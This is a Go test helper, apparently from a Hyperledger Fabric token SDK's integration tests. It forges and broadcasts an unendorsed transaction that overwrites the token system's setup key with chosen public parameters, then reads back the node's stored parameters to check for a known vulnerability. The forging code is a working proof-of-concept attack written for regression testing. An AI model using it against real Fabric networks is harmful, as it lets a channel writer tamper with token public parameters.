/*
Copyright IBM Corp. All Rights Reserved.

SPDX-License-Identifier: Apache-2.0
*/

package views

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"time"

	"github.com/LFDT-Panurus/panurus/token"
	"github.com/LFDT-Panurus/panurus/token/services/network/common/rws/keys"
	"github.com/LFDT-Panurus/panurus/token/services/tokens"
	"github.com/hyperledger-labs/fabric-smart-client/pkg/utils/proto"
	"github.com/hyperledger-labs/fabric-smart-client/platform/common/utils/assert"
	"github.com/hyperledger-labs/fabric-smart-client/platform/fabric"
	"github.com/hyperledger-labs/fabric-smart-client/platform/view/view"
	"github.com/hyperledger/fabric-protos-go-apiv2/common"
	"github.com/hyperledger/fabric-protos-go-apiv2/ledger/rwset"
	"github.com/hyperledger/fabric-protos-go-apiv2/ledger/rwset/kvrwset"
	"github.com/hyperledger/fabric-protos-go-apiv2/peer"
)

// ForgeSetupKey is the input of forgeSetupKeyView.
type ForgeSetupKey struct {
	TMSID token.TMSID
	// PublicParams is the value the forged transaction writes to the setup key.
	PublicParams []byte
}

// ForgedSetupKey is the output of forgeSetupKeyView.
type ForgedSetupKey struct {
	TxID string
	// FinalityError is what the node's finality check reports for the forged transaction.
	// It is empty only if the transaction was found VALID.
	FinalityError string
}

// forgeSetupKeyView broadcasts a transaction, signed by the node's own identity, whose only write
// is the setup key of the TMS namespace and that carries no endorsement. Any channel writer can do
// this: the orderer checks the envelope signature against the channel Writers policy and nothing
// else, and the committing peers keep the transaction in the block marked invalid.
// It then waits for the transaction to be committed and returns what the finality check reports.
type forgeSetupKeyView struct {
	*ForgeSetupKey
}

func (v *forgeSetupKeyView) Call(vctx view.Context) (any, error) {
	tms, err := token.GetManagementService(vctx, token.WithTMSID(v.TMSID))
	assert.NoError(err, "failed to lookup TMS [%s]", v.TMSID)
	id := tms.ID()

	fns, err := fabric.GetFabricNetworkService(vctx, id.Network)
	assert.NoError(err, "failed getting the fabric network service [%s]", id.Network)
	ch, err := fns.Channel(id.Channel)
	assert.NoError(err, "failed getting the channel [%s]", id.Channel)

	setupKey, err := (&keys.Translator{}).CreateSetupKey()
	assert.NoError(err, "failed creating the setup key")

	signer := fns.LocalMembership().DefaultSigningIdentity()
	creator, err := signer.Serialize()
	assert.NoError(err, "failed serializing the creator")
	txID, env := forgeEnvelope(creator, signer.Sign, id.Channel, id.Namespace, setupKey, v.PublicParams)

	assert.NoError(fns.Ordering().Broadcast(vctx.Context(), env), "failed broadcasting the forged transaction")

	out := &ForgedSetupKey{TxID: txID}
	ctx, cancel := context.WithTimeout(vctx.Context(), time.Minute)
	defer cancel()
	if err := ch.Finality().IsFinal(ctx, txID); err != nil {
		out.FinalityError = err.Error()
	}

	return json.Marshal(out)
}

type forgeSigner = func([]byte) ([]byte, error)

func mustMarshal(m proto.Message) []byte {
	b, err := proto.Marshal(m)
	assert.NoError(err, "failed marshalling")

	return b
}

// forgeEnvelope builds a signed endorser transaction with no endorsement that writes key=value in ns.
func forgeEnvelope(creator []byte, sign forgeSigner, channel, ns, key string, value []byte) (string, *common.Envelope) {
	nonce := make([]byte, 24)
	_, err := rand.Read(nonce)
	assert.NoError(err, "failed generating the nonce")
	digest := sha256.Sum256(append(append([]byte{}, nonce...), creator...))
	txID := hex.EncodeToString(digest[:])

	nsRWSet := mustMarshal(&kvrwset.KVRWSet{Writes: []*kvrwset.KVWrite{{Key: key, Value: value}}})
	rwsetBytes := mustMarshal(&rwset.TxReadWriteSet{
		DataModel: rwset.TxReadWriteSet_KV,
		NsRwset:   []*rwset.NsReadWriteSet{{Namespace: ns, Rwset: nsRWSet}},
	})
	resp := mustMarshal(&peer.ProposalResponsePayload{Extension: mustMarshal(&peer.ChaincodeAction{Results: rwsetBytes})})
	spec := mustMarshal(&peer.ChaincodeInvocationSpec{ChaincodeSpec: &peer.ChaincodeSpec{
		ChaincodeId: &peer.ChaincodeID{Name: ns},
		Input:       &peer.ChaincodeInput{Args: [][]byte{[]byte("invoke")}},
	}})
	actionPayload := mustMarshal(&peer.ChaincodeActionPayload{
		ChaincodeProposalPayload: mustMarshal(&peer.ChaincodeProposalPayload{Input: spec}),
		Action:                   &peer.ChaincodeEndorsedAction{ProposalResponsePayload: resp, Endorsements: []*peer.Endorsement{}},
	})
	sigHdr := mustMarshal(&common.SignatureHeader{Creator: creator, Nonce: nonce})
	tx := mustMarshal(&peer.Transaction{Actions: []*peer.TransactionAction{{Header: sigHdr, Payload: actionPayload}}})
	payload := mustMarshal(&common.Payload{
		Header: &common.Header{
			ChannelHeader: mustMarshal(&common.ChannelHeader{
				Type:      int32(common.HeaderType_ENDORSER_TRANSACTION),
				ChannelId: channel,
				TxId:      txID,
				Epoch:     0,
				Timestamp: nil,
			}),
			SignatureHeader: sigHdr,
		},
		Data: tx,
	})
	sig, err := sign(payload)
	assert.NoError(err, "failed signing the forged transaction")

	return txID, &common.Envelope{Payload: payload, Signature: sig}
}

type ForgeSetupKeyViewFactory struct{}

func (p *ForgeSetupKeyViewFactory) NewView(in []byte) (view.View, error) {
	f := &forgeSetupKeyView{ForgeSetupKey: &ForgeSetupKey{}}
	err := json.Unmarshal(in, f.ForgeSetupKey)
	assert.NoError(err, "failed unmarshalling input")

	return f, nil
}

// GetStoredPublicParams is the input of getStoredPublicParamsView.
type GetStoredPublicParams struct {
	TMSID token.TMSID
}

// getStoredPublicParamsView returns the public parameters the node's storage holds as the current
// ones: the ones the node reads first at the next start in the vulnerable code.
type getStoredPublicParamsView struct {
	*GetStoredPublicParams
}

func (v *getStoredPublicParamsView) Call(vctx view.Context) (any, error) {
	tms, err := token.GetManagementService(vctx, token.WithTMSID(v.TMSID))
	assert.NoError(err, "failed to lookup TMS [%s]", v.TMSID)
	svc, err := tokens.GetService(vctx, tms.ID())
	assert.NoError(err, "failed getting the tokens service")
	raw, err := svc.Storage.TokenDB.PublicParams(vctx.Context())
	assert.NoError(err, "failed reading the stored public parameters")

	return raw, nil
}

type GetStoredPublicParamsViewFactory struct{}

func (p *GetStoredPublicParamsViewFactory) NewView(in []byte) (view.View, error) {
	f := &getStoredPublicParamsView{GetStoredPublicParams: &GetStoredPublicParams{}}
	err := json.Unmarshal(in, f.GetStoredPublicParams)
	assert.NoError(err, "failed unmarshalling input")

	return f, nil
}
